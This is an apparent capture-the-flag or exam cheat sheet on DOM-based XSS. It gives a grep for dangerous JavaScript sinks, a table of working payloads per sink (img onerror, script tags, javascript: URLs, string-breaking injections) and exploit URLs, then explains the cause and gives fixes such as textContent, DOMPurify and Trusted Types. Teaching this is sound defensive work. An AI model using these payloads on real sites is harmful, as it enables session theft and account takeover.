# DOM-based XSS

**Signs**: server returns the **same static page** for every parameter value; JS reads
`location.search`, `location.hash`, `URLSearchParams`, `document.referrer`, `postMessage`,
`localStorage` and writes into the page. Payload never appears in the HTTP response (that's the
tell). Hint "the server sends one page, your browser does the rest".

## Find source → sink in the JS
```bash
curl -s $T | grep -nE 'innerHTML|outerHTML|document\.write|insertAdjacentHTML|eval\(|setTimeout\(|Function\(|location\.(search|hash)|URLSearchParams|\.src\s*=|\.href\s*='
```
| Sink | Payload |
|---|---|
| `innerHTML` / `outerHTML` / `insertAdjacentHTML` | `<img src=x onerror=grant()>` (`<script>` does **not** run via innerHTML) |
| `document.write` | `<script>grant()</script>` works |
| `eval`, `setTimeout(str)`, `Function` | plain JS: `grant()` / `');grant();//` |
| `location = ` / `href =` | `javascript:grant()` |
| jQuery `$(input)` / `.html()` | `<img src=x onerror=grant()>` |

## Exploit
```
$T/?card=<img src=x onerror=grant()>
$T/#<img src=x onerror=grant()>          (hash is never sent to the server)
```
Open in a browser; DevTools → Sources → set a breakpoint on the sink to see your value arrive.

Seen in: `xss3` (team card builder: `?card=` copied into `#card.innerHTML`).

## Why it happens
Client-side JavaScript takes data from an attacker-controllable **source** (`location.search`,
`location.hash`, `postMessage`, `localStorage`) and writes it into a dangerous **sink**
(`innerHTML`, `document.write`, `eval`, `setTimeout(string)`, `href=javascript:`). The server may
never see the payload.
```js
const card = new URLSearchParams(location.search).get("card");
document.getElementById("card").innerHTML = card;        // ?card=<img src=x onerror=alert(1)>
```

## Fix
- Use safe sinks: `textContent`, `setAttribute` with validated values, `createElement`.
- If HTML is needed: `DOMPurify.sanitize(card)`; Trusted Types + CSP.

**Explain it (exam)**: "DOM-based XSS (CWE-79): `?card=` is read by the page's JS and assigned to
`innerHTML`, so an `<img onerror>` payload executes. Fix: `textContent`/sanitization, Trusted Types."
